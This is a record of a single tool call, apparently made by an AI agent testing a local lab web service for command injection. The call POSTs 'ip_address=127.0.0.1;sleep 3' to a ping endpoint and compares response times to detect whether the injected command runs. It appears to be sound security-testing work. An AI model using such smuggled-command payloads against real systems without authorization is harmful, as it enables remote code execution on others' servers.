# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~4s if injection works (ping 1s + sleep 3s), ~1s if ; is stripped","directly_call_identifier":"timing_test_semicolon_sleep","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","post-params":"ip_address=127.0.0.1;sleep 3","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32830/ping"}}
```

